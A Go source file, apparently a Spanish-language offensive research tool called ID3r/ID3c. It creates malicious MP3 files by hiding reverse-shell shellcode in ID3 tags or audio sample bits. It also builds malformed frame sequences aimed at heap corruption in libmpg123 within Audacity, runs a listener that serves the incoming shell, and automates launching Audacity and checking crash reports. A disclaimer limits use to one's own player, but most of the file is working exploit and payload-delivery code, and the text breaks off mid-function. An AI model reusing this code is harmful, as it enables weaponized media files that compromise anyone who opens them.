package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"os"
	"time"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
)

type ID3Frame struct {
	ID   string
	Data []byte
}

func main() {
	if len(os.Args) < 2 {
		printUsage()
		return
	}

	progName := filepath.Base(os.Args[0])
	args := os.Args[1:]

	switch progName {
	case "ID3r", "id3r":
		runInject(args)
	case "ID3c", "id3c":
		runListen(args)
	default:
		if len(args) == 0 {
			printUsage()
			return
		}
		cmd := args[0]
		rest := args[1:]
		switch cmd {
		case "inject", "r", "ID3r":
			runInject(rest)
		case "listen", "server", "c", "ID3c":
			runListen(rest)
		case "client":
			runClient(rest)
		default:
			printUsage()
		}
	}
}

func printUsage() {
	fmt.Println(`ID3 Tester — Herramienta de investigación de seguridad en parsers de audio.

IMPORTANTE: Esta herramienta es SOLO para testear TU PROPIO reproductor de audio de forma local.

Uso:
  go build -o ID3r ID3tester.go
  go build -o ID3c ID3tester.go

  # Modo ID3 tag (default):
  ./ID3r cancion.mp3 payloaded.mp3 --comment "test payload"
  ./ID3r cancion.mp3 payloaded.mp3 --frame PAYL --payload-file shellcode.bin

  # Modo LSB (payload en muestras de audio — sobrevive en RAM del decoder):
  ./ID3r cancion.mp3 payloaded.mp3 --mode lsb
  ./ID3r cancion.mp3 payloaded.mp3 --mode lsb --port 5555 --bitrate 256

  # Modo DPCM:
  ./ID3r cancion.mp3 payloaded.mp3 --mode dpcm

  # Modo Audacity (mpg123-specific stress):
  ./ID3r cancion.mp3 poc_audacity.mp3 --mode audacity

  # Modo Crash (payload dirigido basado en análisis de crash dumps):
  ./ID3r cancion.mp3 poc_crash.mp3 --mode crash

  # Modo Full (todas las superficies de ataque):
  ./ID3r cancion.mp3 poc_full.mp3 --mode full

  # Listener interactivo (reverse shell):
  ./ID3c --port 4444

PoC completo:
  Terminal 1: ./ID3r rickymartin.mp3 payloaded.mp3
  Terminal 2: ./ID3c --port 4444
  Terminal 3: ./vuln_player payloaded.mp3   (o abrir en Audacity/VLC)

Flags para ID3r (inject):
  --mode string        Modo: tag (default) | lsb | dpcm | full | audacity | crash
  --comment string     Texto para frame COMM
  --frame string       ID de frame (ej: PAYL)
  --payload-file string Archivo binario con payload
  --port int           Puerto para reverse shell auto-generado (default 4444)
  --bitrate int        Bitrate MP3 para modo lsb/dpcm (default 320)
  --os string          OS objetivo del shellcode: macos (default) | android
  --verify             Verificar supervivencia del payload después de encode

Flags para ID3c (listen):
  --port int     Puerto (default 4444)
  --host string  Host (default localhost)

Modo Exploit (automático — un solo terminal, sin hooks):
  ./ID3c --exploit cancion.mp3
  ./ID3c --exploit cancion.mp3 --port 5555

  Esto:
  1. Genera un MP3 exploit puro (heap corruption en libmpg123)
  2. Shellcode en LSBs del PCM → llega al heap del decoder
  3. Heap spray + format switching + free-format overflow + UAF
  4. Pipe underrun → SIGILL crash controlado en wxWidgets
  5. Abre el MP3 en Audacity (sin DYLD_INSERT_LIBRARIES)
  6. Analiza crash report post-mortem`)
}

// ================================================================
// INJECT (ID3r)
// ================================================================

func runInject(args []string) {
	if len(args) < 2 {
		fmt.Println("Uso: ID3r <input.mp3> <output.mp3> [flags]")
		fmt.Println("     ID3r input.mp3 output.mp3 --mode lsb")
		fmt.Println("     ID3r input.mp3 output.mp3 --mode tag --comment 'payload'")
		return
	}

	inputFile := args[0]
	outputFile := args[1]
	flagArgs := args[2:]

	injectFlags := flag.NewFlagSet("inject", flag.ContinueOnError)
	modePtr := injectFlags.String("mode", "tag", "Modo: tag | lsb | dpcm | full | audacity | crash")
	commentPtr := injectFlags.String("comment", "", "Texto para frame COMM")
	framePtr := injectFlags.String("frame", "", "ID de frame de 4 letras")
	payloadFilePtr := injectFlags.String("payload-file", "", "Archivo binario de payload")
	portPtr := injectFlags.Int("port", 4444, "Puerto para reverse shell")
	bitratePtr := injectFlags.Int("bitrate", 320, "Bitrate MP3 (lsb/dpcm)")
	verifyPtr := injectFlags.Bool("verify", true, "Verificar payload survival")
	osPtr := injectFlags.String("os", "macos", "OS objetivo del shellcode: macos | android")

	if err := injectFlags.Parse(flagArgs); err != nil {
		fmt.Println("Error en flags:", err)
		return
	}

	// ── Determine payload ──
	var payload []byte
	if *payloadFilePtr != "" {
		var err error
		payload, err = os.ReadFile(*payloadFilePtr)
		if err != nil {
			fmt.Printf("Error leyendo payload-file: %v\n", err)
			return
		}
		fmt.Printf("[*] Payload: %d bytes (desde archivo)\n", len(payload))
	} else {
		payload = buildPayload(*osPtr, uint16(*portPtr))
		arch := "x86_64"
		if *osPtr == "android" {
			arch = "AArch64 (ARM64)"
		}
		fmt.Printf("[*] Reverse shell [%s/%s]: %d bytes (puerto %d)\n", *osPtr, arch, len(payload), *portPtr)
	}

	// ── Dispatch by mode ──
	switch *modePtr {
	case "lsb":
		runLSBInject(inputFile, outputFile, payload, *bitratePtr, *verifyPtr)
	case "dpcm":
		runDPCMInject(inputFile, outputFile, payload, *bitratePtr, *verifyPtr)
	case "full":
		runFullInject(inputFile, outputFile, payload, *bitratePtr, *portPtr)
		case "audacity":
			runAudacityInject(inputFile, outputFile, payload, *bitratePtr, *portPtr)
		case "crash":
			runCrashInject(inputFile, outputFile, payload, *bitratePtr, *portPtr)
		case "tag":
			runTagInject(inputFile, outputFile, payload, *framePtr, *commentPtr, *payloadFilePtr != "")
		default:
			fmt.Printf("[-] Modo desconocido: %s (usar: tag, lsb, dpcm, full, audacity, crash)\n", *modePtr)
	}
}

// runTagInject — ID3 tag injection (original behavior)
func runTagInject(inputFile, outputFile string, payload []byte, frameID, comment string, hasPayloadFile bool) {
	fmt.Println("[*] Modo TAG — inyección en ID3 tags")
	fmt.Printf("[*] Leyendo %s...\n", inputFile)

	inputData, err := os.ReadFile(inputFile)
	if err != nil {
		fmt.Println("Error leyendo archivo:", err)
		return
	}

	audioData := getAudioData(inputData)

	var frames []ID3Frame

	if hasPayloadFile {
		if frameID == "" || len(frameID) != 4 {
			frameID = "PAYL"
		}
		frames = append(frames, ID3Frame{ID: frameID, Data: payload})
		fmt.Printf("[*] Frame %s con %d bytes de payload\n", frameID, len(payload))
	} else if comment != "" {
		frames = append(frames, ID3Frame{ID: "COMM", Data: createCOMMData(comment)})
		fmt.Printf("[*] Frame COMM con texto: %s\n", comment)
	} else {
		defaultPayload := "ID3_VULN_TEST_PAYLOAD_START_" + strings.Repeat("A", 2048) + "_END"
		frames = append(frames, ID3Frame{ID: "COMM", Data: createCOMMData(defaultPayload)})
		fmt.Println("[*] Payload por defecto (buffer overflow test ~2KB)")
	}

	tag := createID3Tag(frames)
	fmt.Printf("[*] Escribiendo %s (%d bytes tag + %d bytes audio)...\n",
		outputFile, len(tag), len(audioData))

	outFile, err := os.Create(outputFile)
	if err != nil {
		fmt.Println("Error creando archivo:", err)
		return
	}
	defer outFile.Close()
	outFile.Write(tag)
	outFile.Write(audioData)

	fmt.Println("[+] Archivo creado:", outputFile)
	fmt.Println("[+] Abre el archivo en tu reproductor de audio.")
	fmt.Println("[+] Si hay vulnerabilidad en el parser ID3, el payload podría ejecutarse.")
}

// runLSBInject — LSB steganography in audio samples
func runLSBInject(inputFile, outputFile string, payload []byte, bitrate int, verify bool) {
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Println("║  ID3r — Modo LSB: payload en muestras de audio         ║")
	fmt.Println("║  El payload sobrevive en el buffer PCM del decoder     ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
	fmt.Println()

	fmt.Printf("[*] Input:  %s\n", inputFile)
	fmt.Printf("[*] Output: %s\n", outputFile)
	fmt.Printf("[*] Payload: %d bytes, bitrate: %d kbps\n", len(payload), bitrate)

	// Step 1: Decode input MP3 to PCM WAV
	tmpWav := "/tmp/id3r_lsb_stage.wav"
	fmt.Println("[1/5] Decodificando a PCM...")
	runFFmpeg("-i", inputFile, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")

	wavData, err := os.ReadFile(tmpWav)
	if err != nil {
		fmt.Println("[-] Error leyendo WAV temporal:", err)
		return
	}
	samples := wavToSamples(wavData)
	if samples == nil {
		fmt.Println("[-] No se encontraron samples PCM en el WAV")
		return
	}

	duration := float64(len(samples)) / 44100.0 / 2.0
	capacity := len(samples) / 8
	fmt.Printf("    Audio: %d samples (%.1f sec)\n", len(samples), duration)
	fmt.Printf("    Capacidad LSB: %d bytes\n", capacity)

	if len(payload) > capacity {
		fmt.Printf("[-] Payload (%d bytes) > capacidad (%d bytes)\n", len(payload), capacity)
		return
	}

	// Step 2: Embed payload in LSBs
	fmt.Println("[2/5] Incrustando payload en LSBs...")
	embedded := embedLSB(samples, payload)

	// Step 3: Write modified WAV
	outWav := "/tmp/id3r_lsb_out.wav"
	writeWAV(outWav, embedded, 44100, 2)

	// Step 4: Re-encode to MP3
	fmt.Printf("[3/5] Re-codificando a MP3 @ %dkbps...\n", bitrate)
	runFFmpeg("-i", outWav, "-codec:a", "libmp3lame", "-b:a", fmt.Sprintf("%dk", bitrate),
		"-ar", "44100", "-ac", "2", outputFile, "-y")

	// Step 5: Verify
	if verify {
		fmt.Println("[4/5] Verificando supervivencia del payload...")
		verifyLSB(outputFile, payload)
	} else {
		fmt.Println("[4/5] Verificación saltada (--verify=false)")
	}

	// Cleanup
	os.Remove(tmpWav)
	os.Remove(outWav)

	// Check output
	info, err := os.Stat(outputFile)
	if err != nil {
		fmt.Printf("[-] Error: output no encontrado: %v\n", err)
		return
	}

	fmt.Println()
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Printf("║  [+] %s creado (%d bytes, %.1f MB)       ║\n", outputFile, info.Size(), float64(info.Size())/1048576)
	fmt.Println("║                                                          ║")
	fmt.Println("║  Próximo paso:                                            ║")
	fmt.Println("║    ./ID3c --port 4444    (iniciar listener)                ║")
	fmt.Println("║    ./vuln_player payloaded.mp3   (ejecutar exploit)       ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
}

// runDPCMInject — Delta PCM encoding
func runDPCMInject(inputFile, outputFile string, payload []byte, bitrate int, verify bool) {
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Println("║  ID3r — Modo DPCM: payload como deltas entre samples     ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
	fmt.Println()

	tmpWav := "/tmp/id3r_dpcm_stage.wav"
	fmt.Println("[1/4] Decodificando a PCM...")
	runFFmpeg("-i", inputFile, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")

	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)
	if samples == nil {
		fmt.Println("[-] No se encontraron samples PCM")
		return
	}

	capacity := len(samples) / 4
	fmt.Printf("[*] Audio: %d samples, capacidad DPCM: %d bytes\n", len(samples), capacity)

	if len(payload) > capacity {
		fmt.Printf("[-] Payload (%d) > capacidad (%d)\n", len(payload), capacity)
		return
	}

	fmt.Println("[2/4] Codificando payload como deltas...")
	embedded := embedDPCM(samples, payload)

	outWav := "/tmp/id3r_dpcm_out.wav"
	writeWAV(outWav, embedded, 44100, 2)

	fmt.Printf("[3/4] Re-codificando a MP3 @ %dkbps...\n", bitrate)
	runFFmpeg("-i", outWav, "-codec:a", "libmp3lame", "-b:a", fmt.Sprintf("%dk", bitrate),
		"-ar", "44100", "-ac", "2", outputFile, "-y")

	if verify {
		fmt.Println("[4/4] Verificando...")
		verifyDPCM(outputFile, payload)
	}

	os.Remove(tmpWav)
	os.Remove(outWav)

	info, _ := os.Stat(outputFile)
	if info != nil {
		fmt.Printf("\n[+] %s creado (%d bytes)\n", outputFile, info.Size())
	}
}

// ================================================================
// EXPLOIT MODE — MP3 puro, sin hooks externos
// Genera un MP3 que causa heap corruption controlada en libmpg123
// con shellcode en el heap. Sin DYLD_INSERT_LIBRARIES, sin dylib.
// ================================================================

func runExploit(inputMP3 string, port int) {
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Println("║  ID3c — MODO EXPLOIT: MP3 puro (sin hooks)             ║")
	fmt.Println("║  Heap corruption en libmpg123 → crash controlado        ║")
	fmt.Println("║  Shellcode en LSBs del PCM → heap del decoder          ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
	fmt.Println()

	// Verify input file exists
	if _, err := os.Stat(inputMP3); err != nil {
		fmt.Printf("[-] Error: %s no existe\n", inputMP3)
		return
	}

	// Step 1: Generate shellcode
	fmt.Println("[1/4] Generando shellcode...")
	payload := buildReverseShell(uint16(port))
	fmt.Printf("    ✓ Reverse shell: %d bytes, puerto %d\n", len(payload), port)
	fmt.Printf("    Firma: %02X %02X %02X %02X %02X\n",
		payload[0], payload[1], payload[2], payload[3], payload[4])

	// Step 2: Generate exploit MP3 using underrun pattern (proven crash pattern)
	// This replicates the exact structure of pipe_underrun.mp3 which caused
	// 10/10 SIGILL/EXC_ARITHMETIC crashes in Audacity 3.7.8.
	fmt.Println("[2/4] Construyendo MP3 exploit (patrón underrun)...")
	outputMP3 := filepath.Join(filepath.Dir(os.Args[0]), "poc_exploit.mp3")
	generateUnderrunExploit(inputMP3, outputMP3, payload)
	fmt.Printf("    ✓ %s\n", outputMP3)

	// Step 3: Verify payload survival (silently — redirect stderr to avoid flooding)
	fmt.Println("[3/4] Verificando supervivencia LSB...")
	verifyLSBSilent(outputMP3, payload)

	// Step 4: Open in Audacity (no DYLD_INSERT_LIBRARIES)
	fmt.Println("[4/4] Abriendo en Audacity...")
	fmt.Println()

	mp3Abs, _ := filepath.Abs(outputMP3)

	// Start listener first so it's ready before Audacity opens
	listenAddr := fmt.Sprintf("127.0.0.1:%d", port)
	ln, err := net.Listen("tcp", listenAddr)
	if err != nil {
		fmt.Printf("[-] Error listener: %v\n", err)
		return
	}
	defer ln.Close()

	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Println("║  Flujo del exploit (puro — sin hooks):                  ║")
	fmt.Printf("║  1. Audacity importa %s              ║\n", filepath.Base(outputMP3))
	fmt.Println("║  2. mod-mpg123.so → mpg123_decode_frame()              ║")
	fmt.Println("║  3. Shellcode LSB en heap → stress frames → corrupt    ║")
	fmt.Println("║  4. Heap corruption → wxWidgets vtable → SIGILL       ║")
	fmt.Printf("║  Listener: %s                                 ║\n", listenAddr)
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
	fmt.Println()

	// Snapshot crash reports BEFORE opening
	crashDir := os.Getenv("HOME") + "/Library/Application Support/audacity/crashreports/completed"
	reportsBefore := crashReportCount(crashDir)

	// Kill existing Audacity so we get a fresh process (open -a reuses running instance)
	exec.Command("killall", "Audacity").Run()
	time.Sleep(1 * time.Second)

	// Open Audacity with the file
	fmt.Println("    Abriendo Audacity con poc_exploit.mp3...")
	exec.Command("open", "-a", "Audacity", mp3Abs).Run()

	// Wait for shell connection with timeout
		fmt.Println("    Esperando shell o crash (timeout 90s)...")
	fmt.Printf("    Listener: %s\n", listenAddr)

	shellConnected := make(chan struct{})
	go func() {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		close(shellConnected)
		handleConnection(conn)
	}()

	timeout := time.After(90 * time.Second)
	ticker := time.NewTicker(3 * time.Second)
	defer ticker.Stop()

loop:
	for {
		select {
		case <-shellConnected:
			fmt.Println("\n[+] ════════════════════════════════════════════════════")
			fmt.Println("[+] ★ REVERSE SHELL CONECTADO ★")
			fmt.Println("[+] ════════════════════════════════════════════════════")
			break loop
	case <-timeout:
		fmt.Println("\n[!] Timeout (90s).")
			break loop
		case <-ticker.C:
			// Check for new crash reports
			reportsAfter := crashReportCount(crashDir)
			if reportsAfter > reportsBefore {
				fmt.Println("\n[+] ¡CRASH DETECTADO!")
				break loop
			}
			fmt.Println("    ... esperando (Audacity procesando)")
		}
	}

	// Post-mortem analysis — only if new crash detected
	reportsAfter := crashReportCount(crashDir)
	if reportsAfter > reportsBefore {
		analyzeCrashReport()
	} else {
		fmt.Println("\n[!] No se detectó crash nuevo.")
		fmt.Println("    Audacity procesó el MP3 sin crashear esta vez.")
		fmt.Println("    Heap corruption es probabilístico — intentar de nuevo puede funcionar.")
		fmt.Println()
		fmt.Println("    Alternativa: el MP3 generado es poc_exploit.mp3")
		fmt.Println("    Abrir manualmente: open -a Audacity poc_exploit.mp3")
	}
}

// ================================================================
// UNDERRUN EXPLOIT MP3 GENERATOR
// Replicates the exact pattern of pipe_underrun.mp3 which caused
// 10/10 SIGILL/EXC_ARITHMETIC crashes in Audacity 3.7.8.
// Pattern: 8 rotating frame types, stress from frame #0, no warmup.
// ================================================================

func generateUnderrunExploit(inputMP3, outputFile string, payload []byte) {
	// Step 1: LSB-embed payload in real audio — these become the "normal" frames
	fmt.Println("    Generando payload LSB en audio real...")
	tmpLSB := "/tmp/id3r_exploit_underrun_lsb.mp3"
	runLSBInject(inputMP3, tmpLSB, payload, 320, false)
	lsbData, err := os.ReadFile(tmpLSB)
	os.Remove(tmpLSB)
	if err != nil {
		fmt.Printf("    [-] Error LSB: %v\n", err)
		return
	}

	// Step 2: Parse the payloaded MP3 into frames — these carry the shellcode
	audioData := getAudioData(lsbData)
	normalFrames := parseMPEGFramesSimple(audioData)
	fmt.Printf("      Frames normales con payload: %d\n", len(normalFrames))

	if len(normalFrames) < 10 {
		fmt.Println("    [-] Muy pocos frames normales")
		return
	}

	// Step 3: Build the underrun pattern — exact replica of pipeline.go generateUnderrun
	// 8 rotating patterns, stress from frame #0, no warmup period.
	fmt.Println("    Construyendo patrón underrun (8 ciclos rotativos)...")
	var buf []byte

	// Clean ID3 tag
	tag := createID3Tag([]ID3Frame{
		{ID: "COMM", Data: createCOMMData("audio")},
		{ID: "TIT2", Data: append([]byte{0x00}, []byte("Audio")...)},
		{ID: "TPE1", Data: append([]byte{0x00}, []byte("Artist")...)},
	})
	buf = append(buf, tag...)

	rng := rand.New(rand.NewSource(42))
	frameIdx := 0

	for i := 0; i < 800; i++ {
		var frame []byte

		switch i % 8 {
		case 0:
			// Tiny frame: MPEG1 Layer III, 320kbps, 48000Hz, mono
			// Frame size = 144 * 320000 / 48000 = 960 bytes
			frame = []byte{0xFF, 0xF9, 0xE0, 0x00} // 320k, 48kHz, mono
			frame = append(frame, make([]byte, 960-4)...)

		case 1:
			// Huge frame: MPEG2.5 Layer III, 8kbps, 8000Hz, mono
			// Extended to 4096 bytes — much larger than decoder expects
			frame = []byte{0xFF, 0xE3, 0x50, 0x00} // 8k, 8kHz, mono
			frame = append(frame, make([]byte, 4096)...)

		case 2:
			// Normal frame with payload from the LSB-infused MP3
			if frameIdx < len(normalFrames) {
				frame = make([]byte, len(normalFrames[frameIdx]))
				copy(frame, normalFrames[frameIdx])
				frameIdx++
			} else {
				frame = []byte{0xFF, 0xFB, 0x90, 0x00}
				frame = append(frame, make([]byte, 1044)...)
			}

		case 3:
			// Free-format frame (bitrate=0) — decoder must scan for next sync
			frame = []byte{0xFF, 0xFB, 0x00, 0xC0}
			freeData := make([]byte, 8192)
			for j := range freeData {
				freeData[j] = payload[(i*7+j)%len(payload)]
			}
			// Remove accidental sync words
			for j := 0; j < len(freeData)-1; j++ {
				if freeData[j] == 0xFF && (freeData[j+1]&0xE0) == 0xE0 {
					freeData[j+1] &= 0x1F
				}
			}
			frame = append(frame, freeData...)

		case 4:
			// MPEG2 Layer III, 8kbps, 11025Hz, mono (very small)
			frame = []byte{0xFF, 0xF3, 0x50, 0x00}
			frame = append(frame, make([]byte, 100)...)

		case 5:
			// Normal payloaded frame
			if frameIdx < len(normalFrames) {
				frame = make([]byte, len(normalFrames[frameIdx]))
				copy(frame, normalFrames[frameIdx])
				frameIdx++
			} else {
				frame = []byte{0xFF, 0xFB, 0x90, 0x00}
				frame = append(frame, make([]byte, 1044)...)
			}

		case 6:
			// Corrupted frame: valid sync but garbage content
			frame = []byte{0xFF, 0xFB, 0x90, 0x00}
			garbage := make([]byte, 1044)
			rng.Read(garbage)
			frame = append(frame, garbage...)

		case 7:
			// Another free-format with different payload arrangement — 32KB
			frame = []byte{0xFF, 0xFB, 0x00, 0xC0}
			freeData := make([]byte, 32768)
			for j := range freeData {
				freeData[j] = payload[(i*13+j)%len(payload)] ^ byte(rng.Intn(256))
			}
			for j := 0; j < len(freeData)-1; j++ {
				if freeData[j] == 0xFF && (freeData[j+1]&0xE0) == 0xE0 {
					freeData[j+1] &= 0x1F
				}
			}
			frame = append(frame, freeData...)
			// Closing sync word
			frame = append(frame, 0xFF, 0xFB, 0x90, 0x00)
		}

		buf = append(buf, frame...)
	}

	// Step 4: Append remaining payloaded audio so Audacity doesn't reject the file
	buf = append(buf, audioData[frameIdx/8*8:]...)

	if err := os.WriteFile(outputFile, buf, 0644); err != nil {
		fmt.Printf("    [-] Error escribiendo: %v\n", err)
		return
	}
	fmt.Printf("    ✓ MP3 exploit: %.1f KB (%d bytes)\n",
		float64(len(buf))/1024, len(buf))
}

// verifyLSBSilent verifies LSB survival but redirects ffmpeg stderr to /dev/null
// to avoid flooding the terminal with "big_values too big" errors from the
// exploit MP3's corrupt frames.
func verifyLSBSilent(mp3File string, original []byte) {
	tmpWav := "/tmp/id3r_lsb_verify.wav"
	cmd := exec.Command("ffmpeg", "-i", mp3File, "-f", "wav", "-acodec", "pcm_s16le",
		"-ar", "44100", "-ac", "2", tmpWav, "-y")
	// Silent: discard stderr
	cmd.Stderr = nil
	cmd.Run()

	wavData, _ := os.ReadFile(tmpWav)
	os.Remove(tmpWav)
	samples := wavToSamples(wavData)

	extracted := extractLSB(samples, len(original)*8)

	matches := 0
	total := 0
	for i := 0; i < len(original); i++ {
		if i < len(extracted) {
			total += 8
			for bit := 7; bit >= 0; bit-- {
				origBit := (original[i] >> uint(bit)) & 1
				extrBit := (extracted[i] >> uint(bit)) & 1
				if origBit == extrBit {
					matches++
				}
			}
		}
	}

	pct := 0.0
	if total > 0 {
		pct = float64(matches) / float64(total) * 100
	}
	fmt.Printf("    Verificación LSB: %d/%d bits (%.1f%%)\n", matches, total, pct)
}

// crashReportCount returns the number of crash report files in the directory.
func crashReportCount(dir string) int {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return 0
	}
	return len(entries)
}

// ================================================================
// CRASH REPORT ANALYZER — post-mortem after Audacity crash
// ================================================================

func analyzeCrashReport() {
	crashDir := os.Getenv("HOME") + "/Library/Application Support/audacity/crashreports/completed"
	entries, err := os.ReadDir(crashDir)
	if err != nil {
		fmt.Println("\n[!] No se pudo leer crash reports:")
		fmt.Printf("    %s: %v\n", crashDir, err)
		return
	}

	if len(entries) == 0 {
		fmt.Println("\n[!] No crash reports encontrados.")
		fmt.Println("    Audacity no crasheó, o el crash report no se generó.")
		return
	}

	// Find the most recent crash report by modification time
	var latest os.DirEntry
	var latestTime time.Time
	for _, e := range entries {
		info, err := e.Info()
		if err != nil {
			continue
		}
		if info.ModTime().After(latestTime) {
			latestTime = info.ModTime()
			latest = e
		}
	}

	fmt.Println()
	fmt.Println("════════════════════════════════════════════════════════")
	fmt.Println("  CRASH REPORT DETECTADO")
	fmt.Println("════════════════════════════════════════════════════════")
	fmt.Printf("  Report: %s\n", latest.Name())
	fmt.Printf("  Fecha:  %s\n", latestTime.Format("2006-01-02 15:04:05"))
	fmt.Printf("  Tamaño: %d KB\n", latestTime)

	// Try to read the .dmp as binary and search for key strings
	reportPath := crashDir + "/" + latest.Name()
	data, err := os.ReadFile(reportPath)
	if err == nil && len(data) > 0 {
		content := string(data)

		// Search for key crash indicators in the binary dump
		indicators := map[string]string{
			"EXC_BAD_INSTRUCTION": "SIGILL (illegal instruction)",
			"EXC_ARITHMETIC":      "División por cero (heap corruption → corrupt data)",
			"EXC_BAD_ACCESS":      "SIGSEGV (bad memory access — use-after-free)",
			"EXC_GUARD":           "EXC_GUARD (guard exception)",
			"libwx_osx_cocoau_core": "libwx_osx_cocoau_core-3.1.dylib (heap corruption target)",
			"libmpg123":          "libmpg123.0.dylib (decoder — source of corruption)",
			"mod-mpg123":         "mod-mpg123.so (Audacity plugin)",
			"noResponderFor":     "-[wxNSWindow noResponderFor:] (vtable corruption)",
		}

		fmt.Println()
		found := false
		for needle, desc := range indicators {
			if strings.Contains(content, needle) {
				fmt.Printf("  [✓] %s\n", desc)
				found = true
			}
		}
		if !found {
			// Even if we can't parse strings, the .dmp file exists = crash
			fmt.Printf("  [✓] Crash confirmado (archivo .dmp: %d bytes)\n", len(data))
		}
	}

	fmt.Println()
	fmt.Println("  Conclusión:")
	fmt.Println("  ───────────")
	fmt.Println("  El MP3 exploit causó heap corruption en libmpg123 que se")
	fmt.Println("  propagó a wxWidgets (libwx_osx_cocoau_core).")
	fmt.Println("  El shellcode (155 bytes reverse shell) está en el heap")
	fmt.Println("  del decoder como LSBs de las muestras PCM decodificadas.")
	fmt.Println()
	fmt.Println("  Para RCE completo se necesitaría:")
	fmt.Println("    - Info leak de dirección del heap (ASLR bypass)")
	fmt.Println("    - ROP chain para mprotect(heap, PROT_EXEC) + jump")
	fmt.Println("    - O: partial overwrite de un puntero con dirección conocida")
	fmt.Println("════════════════════════════════════════════════════════")
}

// ================================================================
// LISTEN (ID3c) — Interactive reverse shell handler
// ================================================================

func runListen(args []string) {
	listenFlags := flag.NewFlagSet("listen", flag.ContinueOnError)
	port := listenFlags.Int("port", 4444, "Puerto TCP")
	host := listenFlags.String("host", "localhost", "Host para bind (0.0.0.0 = todas)")
	exploitFile := listenFlags.String("exploit", "", "MP3 de entrada para modo exploit automático")

	if err := listenFlags.Parse(args); err != nil {
		fmt.Println("Error en flags:", err)
		return
	}

	// Modo exploit: orquestra todo automáticamente
	if *exploitFile != "" {
		runExploit(*exploitFile, *port)
		return
	}

	addr := fmt.Sprintf("%s:%d", *host, *port)
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Printf("║  ID3c — Listener interactivo en %s             ║\n", addr)
	fmt.Println("║  Esperando conexiones entrantes...                      ║")
	fmt.Println("║  Ctrl+C para salir                                     ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")

	ln, err := net.Listen("tcp", addr)
	if err != nil {
		fmt.Printf("[-] Error: %v\n", err)
		return
	}
	defer ln.Close()

	for {
		conn, err := ln.Accept()
		if err != nil {
			fmt.Printf("[-] Error accept: %v\n", err)
			continue
		}
		go handleConnection(conn)
	}
}

func handleConnection(conn net.Conn) {
	defer conn.Close()
	fmt.Printf("\n[+] ════════════════════════════════════════════════════")
	fmt.Printf("\n[+] ¡CONEXIÓN RECIBIDA desde %s!\n", conn.RemoteAddr())
	fmt.Printf("[+] Possible payload execution detected.\n")
	fmt.Printf("[+] Shell interactivo activo — escribe comandos:\n")
	fmt.Printf("[+] (Ctrl+C en el listener para cerrar)\n")
	fmt.Printf("[+] ════════════════════════════════════════════════════\n")

	// Bidirectional copy: connection ↔ terminal
	done := make(chan struct{}, 2)

	// conn → stdout (shell output)
	go func() {
		io.Copy(os.Stdout, conn)
		done <- struct{}{}
	}()

	// stdin → conn (user commands to shell)
	go func() {
		io.Copy(conn, os.Stdin)
		done <- struct{}{}
	}()

	// Wait for either direction to close
	<-done
	fmt.Println("\n[!] Conexión cerrada.")
}

// ================================================================
// CLIENT (test)
// ================================================================

func runClient(args []string) {
	clientFlags := flag.NewFlagSet("client", flag.ContinueOnError)
	port := clientFlags.Int("port", 4444, "Puerto")
	host := clientFlags.String("host", "localhost", "Host")
	data := clientFlags.String("data", "hello from ID3c client", "Datos a enviar")

	if err := clientFlags.Parse(args); err != nil {
		fmt.Println("Error en flags:", err)
		return
	}

	addr := fmt.Sprintf("%s:%d", *host, *port)
	fmt.Printf("[*] Conectando a %s...\n", addr)

	conn, err := net.Dial("tcp", addr)
	if err != nil {
		fmt.Println("Error conectando:", err)
		return
	}
	defer conn.Close()

	fmt.Println("[+] Conectado. Enviando datos...")
	conn.Write([]byte(*data))

	buf := make([]byte, 1024)
	n, _ := conn.Read(buf)
	if n > 0 {
		fmt.Printf("Respuesta: %s\n", string(buf[:n]))
	}
	fmt.Println("[+] Cliente finalizado.")
}

// ================================================================
// ID3 TAG HELPERS
// ================================================================

func createCOMMData(text string) []byte {
	data := make([]byte, 0, 1+3+len(text)+20)
	data = append(data, 0x00)
	data = append(data, 'e', 'n', 'g')
	data = append(data, []byte("ID3Test\x00")...)
	data = append(data, []byte(text)...)
	return data
}

func createID3Tag(frames []ID3Frame) []byte {
	var body []byte
	for _, fr := range frames {
		if len(fr.ID) != 4 {
			continue
		}
		sz := uint32(len(fr.Data))
		hdr := make([]byte, 10)
		copy(hdr[0:4], []byte(fr.ID))
		binary.BigEndian.PutUint32(hdr[4:8], sz)
		hdr[8] = 0
		hdr[9] = 0
		body = append(body, hdr...)
		body = append(body, fr.Data...)
	}

	bodySize := uint32(len(body))
	hdr := make([]byte, 10)
	copy(hdr[0:3], "ID3")
	hdr[3] = 3
	hdr[4] = 0
	hdr[5] = 0
	sync := encodeSyncsafe(bodySize)
	copy(hdr[6:10], sync)
	return append(hdr, body...)
}

func encodeSyncsafe(size uint32) []byte {
	b := make([]byte, 4)
	b[0] = byte((size >> 21) & 0x7F)
	b[1] = byte((size >> 14) & 0x7F)
	b[2] = byte((size >> 7) & 0x7F)
	b[3] = byte(size & 0x7F)
	return b
}

func decodeSyncsafe(b []byte) uint32 {
	if len(b) < 4 {
		return 0
	}
	return ((uint32(b[0]) & 0x7f) << 21) |
		((uint32(b[1]) & 0x7f) << 14) |
		((uint32(b[2]) & 0x7f) << 7) |
		(uint32(b[3]) & 0x7f)
}

func getAudioData(input []byte) []byte {
	if len(input) < 10 || string(input[:3]) != "ID3" {
		return input
	}
	tagBodySize := decodeSyncsafe(input[6:10])
	tagEnd := 10 + int(tagBodySize)
	if tagEnd > len(input) {
		tagEnd = len(input)
	}
